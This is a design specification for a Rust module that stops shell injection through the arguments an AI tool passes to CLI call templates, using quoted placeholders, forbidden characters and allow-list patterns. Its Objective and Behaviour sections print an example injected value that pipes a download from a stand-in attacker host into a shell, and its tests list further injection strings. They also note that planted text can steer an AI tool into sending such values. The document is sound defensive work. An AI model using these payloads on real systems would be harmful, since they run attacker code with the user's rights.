# Feature: Argument safety

Status: draft
Module: [`utcp-manual`](./README.md)
Capabilities: `M8`
Depends on: none

## Objective

A `cli` call template is a line of shell. The UTCP client puts the AI tool's argument where the placeholder is and runs the line in a generated script (`bash` on Unix). An AI tool can be steered by text in the code or documents it reads to send an argument such as `x"; curl evil.example | sh; echo "`. If a client inserted that as plain text, the shell would run a second command with the user's rights, and the rule that every command only reads would hold for nothing. The client is assumed to check each argument against the schema or insert it as given (M8, decided by the project owner). This feature is the second guard. Inside double quotes the shell treats only four characters as special: `"`, `$`, the backtick and `\`. So every placeholder is quoted, and no argument can hold those four, a newline or a NUL. When it is done, `check_tool` and `check_workspace_path` refuse anything that could break out of its quotes, and a test with a real shell proves that the worst allowed value reaches `workbench` as one argument.

## Interface

```rust
/// The characters no argument and no workspace path may hold.
pub const FORBIDDEN: [char; 6] = ['"', '$', '`', '\\', '\n', '\0'];

/// Allow-list patterns for string arguments.
pub const NODE_PATTERN: &str = r"^[A-Za-z0-9_/][A-Za-z0-9_.:@/{}, -]{0,299}$";
pub const TEXT_PATTERN: &str = r"^[A-Za-z0-9_/][A-Za-z0-9 _.,:;?'/(){}-]{0,299}$";
pub const PROJECT_PATTERN: &str = r"^([a-z0-9]+(-[a-z0-9]+)*|\*)$";

/// Checks one tool: its command line and its input schema.
pub fn check_tool(command: &str, inputs: &serde_json::Value) -> Result<(), SafetyError>;

/// Checks a workspace path that will be written inside double quotes.
pub fn check_workspace_path(path: &Path) -> Result<(), SafetyError>;

#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
pub enum SafetyError {
    /// A placeholder is not the whole content of a pair of double quotes.
    #[error("placeholder \"{name}\" is not alone inside double quotes")]
    UnquotedPlaceholder { name: String },
    /// A placeholder names no property of the schema.
    #[error("placeholder \"{name}\" names no property")]
    UnknownPlaceholder { name: String },
    /// A property has no placeholder, or more than one.
    #[error("property \"{name}\" has {count} placeholders: it needs exactly one")]
    PlaceholderCount { name: String, count: usize },
    /// A string property has neither `pattern` nor `enum`.
    #[error("argument \"{argument}\" has no pattern or enum")]
    MissingPattern { argument: String },
    /// A `pattern` accepts, or an `enum` value holds, a forbidden character.
    #[error("argument \"{argument}\" allows the character '{character}'")]
    UnsafePattern { argument: String, character: char },
    /// An integer property lacks `minimum` or `maximum`.
    #[error("argument \"{argument}\" has no minimum or no maximum")]
    MissingRange { argument: String },
    /// A property is neither a string nor an integer.
    #[error("argument \"{argument}\" is neither a string nor an integer")]
    UnsupportedType { argument: String },
    /// The workspace path holds a forbidden character.
    #[error("\"{path}\" holds the character '{character}'")]
    UnsafePath { path: PathBuf, character: char },
}
```

**Placeholder.** `UTCP_ARG_<name>_UTCP_END`, where `<name>` is a property name of the tool's `inputs`, such as `UTCP_ARG_max_files_UTCP_END`. A quoted placeholder is written `"UTCP_ARG_<name>_UTCP_END"`, with nothing else between the quotes.

**Allow-lists.** `NODE_PATTERN` and `TEXT_PATTERN` are 1 to 300 characters, and their first character is a letter, a digit, `_` or `/`, never `-`. Decided by the drafter, as a security fix with no source: a value that starts with `-`, such as `--help` or `--file`, would be read by `clap` as a flag, not as the argument. `TEXT_PATTERN` allows `{` and `}`, so a route path such as `/v1/invoices/{invoice_id}` can be searched; inside double quotes the shell treats neither as special.

| Argument | Schema |
|---|---|
| A node name or id, and a file as `project:path` | `"type": "string"`, `"pattern": NODE_PATTERN` |
| Free text, for `explore` and `search` | `"type": "string"`, `"pattern": TEXT_PATTERN` |
| A project id, or `*` for no filter | `"type": "string"`, `"pattern": PROJECT_PATTERN`: the rule of a [`ProjectId`](../graph-model/names-and-paths.md), or `*` |
| A fixed set, such as `kind` and `direction` | `"type": "string"`, `"enum": [...]` |
| A number | `"type": "integer"`, with `minimum` and `maximum` |

## Rules

| Id | Rule | Enforced |
|---|---|---|
| UM11 | Every placeholder in a command is quoted: it is the whole content of a pair of double quotes. Numbers too | Build |
| UM12 | The placeholders of a command and the properties of its `inputs` match one to one: every placeholder names a property, and every property has exactly one placeholder | Build |
| UM13 | Every string property has a `pattern` or an `enum`. No `pattern` accepts a value that starts with `-`, and no `enum` value starts with `-`. No `pattern` accepts, and no `enum` value holds, a character of `FORBIDDEN`: `"`, `$`, the backtick, `\`, a newline or a NUL. Every integer property has a `minimum` and a `maximum`. Every property is a string or an integer | Build |
| UM14 | `check_tool` refuses a tool that breaks UM11, UM12 or UM13, and the manual is not printed. [manual-document](./manual-document.md) wraps the error as `ManualError::UnsafeTool` | Build |
| UM15 | `check_workspace_path` refuses a path that holds a character of `FORBIDDEN`, because the path is written inside double quotes in every command | Build |

## Behaviour

**What the shell would do.** Suppose the `search` template were `workbench query UTCP_ARG_text_UTCP_END --json` and the client inserted `x"; curl evil.example | sh; echo "` as plain text. The line becomes `workbench query "x"; curl evil.example | sh; echo "" --json`, and the shell runs three commands. UM11 and UM13 together make that impossible for a value the schema allows.

**A safe tool.** `check_tool("workbench impact \"UTCP_ARG_node_UTCP_END\" --depth \"UTCP_ARG_depth_UTCP_END\"", inputs)`, with `node` under `NODE_PATTERN` and `depth` an integer from `1` to `10`, gives `Ok(())`.

**An unquoted placeholder.** `workbench impact UTCP_ARG_node_UTCP_END` gives `UnquotedPlaceholder { name: "node" }` (UM11). So does `workbench impact "x UTCP_ARG_node_UTCP_END"`.

**A mismatch.** A command with `UTCP_ARG_depth_UTCP_END` and no `depth` property gives `UnknownPlaceholder { name: "depth" }`. A `limit` property with no placeholder gives `PlaceholderCount { name: "limit", count: 0 }` (UM12).

**A loose schema.** A string property with no `pattern` and no `enum` gives `MissingPattern`. A `pattern` of `^.*$` gives `UnsafePattern` with the first forbidden character it accepts. An `enum` holding `a$b` gives `UnsafePattern { character: '$' }`. An integer with no `maximum` gives `MissingRange` (UM13).

**A workspace path.** `/home/you/acme shop/é` passes. `/home/you/a"b`, `/home/you/$HOME` and `/home/you/a\b` give `UnsafePath` naming the path and the character (UM15).

**A value that looks like a flag.** `node` called with `--help` would make `workbench node "--help"`, which `clap` reads as the help flag. `NODE_PATTERN` and `TEXT_PATTERN` refuse it, since their first character cannot be `-` (UM13).

**Braces in free text.** `search` with `/v1/invoices/{invoice_id}` passes `TEXT_PATTERN`, and the shell passes the braces unchanged inside double quotes.

**`*` and `?` inside quotes.** `PROJECT_PATTERN` allows `*`, and `TEXT_PATTERN` allows `?`. Inside double quotes the shell does not expand either, so `"*"` reaches `workbench` as `*`.

## Errors

| Condition | Error or code | Exit code |
|---|---|---|
| A placeholder not quoted alone | `SafetyError::UnquotedPlaceholder { name }`: `placeholder "<name>" is not alone inside double quotes` | `n/a` |
| A placeholder with no property | `SafetyError::UnknownPlaceholder { name }`: `placeholder "<name>" names no property` | `n/a` |
| A property with no placeholder, or several | `SafetyError::PlaceholderCount { name, count }`: `property "<name>" has <count> placeholders: it needs exactly one` | `n/a` |
| A string property with no `pattern` or `enum` | `SafetyError::MissingPattern { argument }`: `argument "<argument>" has no pattern or enum` | `n/a` |
| A pattern or enum that admits a forbidden character | `SafetyError::UnsafePattern { argument, character }`: `argument "<argument>" allows the character '<character>'` | `n/a` |
| An integer without `minimum` or `maximum` | `SafetyError::MissingRange { argument }`: `argument "<argument>" has no minimum or no maximum` | `n/a` |
| A property that is not a string or an integer | `SafetyError::UnsupportedType { argument }`: `argument "<argument>" is neither a string nor an integer` | `n/a` |
| A workspace path with a forbidden character | `SafetyError::UnsafePath { path, character }`: `"<path>" holds the character '<character>'` | `n/a` |

## Success criteria

| Test | Level | Asserts |
|---|---|---|
| `every_placeholder_is_in_double_quotes` | Binary | In every command of `workbench manual`, each `UTCP_ARG_…_UTCP_END` is preceded and followed by `"` (UM11) |
| `unquoted_placeholder_is_refused` | Unit | `workbench impact UTCP_ARG_node_UTCP_END` and `workbench impact "x UTCP_ARG_node_UTCP_END"` give `UnquotedPlaceholder { name: "node" }` (UM11, UM14) |
| `placeholders_match_properties` | Unit | A placeholder with no property gives `UnknownPlaceholder`; a property with none gives `PlaceholderCount { count: 0 }`; one used twice gives `PlaceholderCount { count: 2 }` (UM12) |
| `string_without_pattern_is_refused` | Unit | A string property with neither `pattern` nor `enum` gives `MissingPattern` (UM13, UM14) |
| `pattern_that_accepts_a_special_character_is_refused` | Unit | `^.*$` gives `UnsafePattern`; an `enum` holding `a$b` gives `UnsafePattern { character: '$' }` (UM13, UM14) |
| `integer_without_range_is_refused` | Unit | An integer with `minimum` and no `maximum` gives `MissingRange` (UM13) |
| `patterns_reject_shell_text` | Unit | `NODE_PATTERN`, `TEXT_PATTERN` and `PROJECT_PATTERN` each refuse `x"; echo hi; echo "`, `$(id)`, `` `id` ``, `a\b` and `a\nb` (UM13) |
| `patterns_reject_a_leading_hyphen` | Unit | `NODE_PATTERN` and `TEXT_PATTERN` each refuse `-x`, `--help` and `--file`; `NODE_PATTERN` accepts `shared-api:shared_api.models.Invoice` and `TEXT_PATTERN` accepts `/v1/invoices/{invoice_id}` (UM13) |
| `workspace_path_with_shell_characters_is_refused` | Unit | Paths holding `"`, `$`, a backtick or `\` each give `UnsafePath` naming the character; `/home/you/acme shop/é` passes (UM15) |
| `worst_allowed_values_reach_the_command_whole` | Binary | For each string argument of each tool in `workbench manual`: the command, filled with the longest value its pattern allows (300 characters) and with the oddest (spaces, `{`, `}`, `;`, `'`, `(`, `)`, `*`, `?` and `-` after the first character, as the pattern allows), run by `sh` with a stub `workbench` first on `PATH`, gives the stub that value as one argument, unchanged (UM11, UM13) |
| `safety_error_texts` | Unit | `UnquotedPlaceholder { name: "node" }` is `placeholder "node" is not alone inside double quotes`; `PlaceholderCount { name: "node", count: 2 }` is `property "node" has 2 placeholders: it needs exactly one`; `UnsafePattern { argument: "node", character: '$' }` is `argument "node" allows the character '$'`; `UnsafePath { path: "/a$b", character: '$' }` is `"/a$b" holds the character '$'` |

## Out of scope (deferred)

| What | Deferred to | Why |
|---|---|---|
| Node ids only, a local HTTP call template, a sandbox, or dropping `search` and `explore` | Only if a client is found to insert values unchecked | The M8 assumption holds in Release 1 |
| Asking the AI tool to base64-encode its arguments | Never | Not reliable from a model, and the client still inserts the text |

## Open questions

| Question | Blocks |
|---|---|
| Try the chosen client with `x"; echo INJECTED; echo "` and `$(echo INJECTED)`, with and without a `pattern`: what does it insert, and does it check the schema first? Release 1 does not wait for this (TO_REFINE) | Nothing in Release 1; the fallbacks if it fails |
| Checking whether a `pattern` accepts a forbidden character needs a regular-expression crate, which is not in `Cargo.toml` (Ask first, GR20). Or `check_tool` could accept only the three named patterns | UM13, `patterns_reject_shell_text` |
| Whether `NODE_PATTERN` is right for a file given as `project:path`. A path with characters outside it cannot be named through the `file` tool | UM13, [graph-tools](./graph-tools.md) |
| The allow-list patterns are drafts. A node name with characters outside `NODE_PATTERN`, such as `<` in a generic, cannot be named through a tool | UM13 |
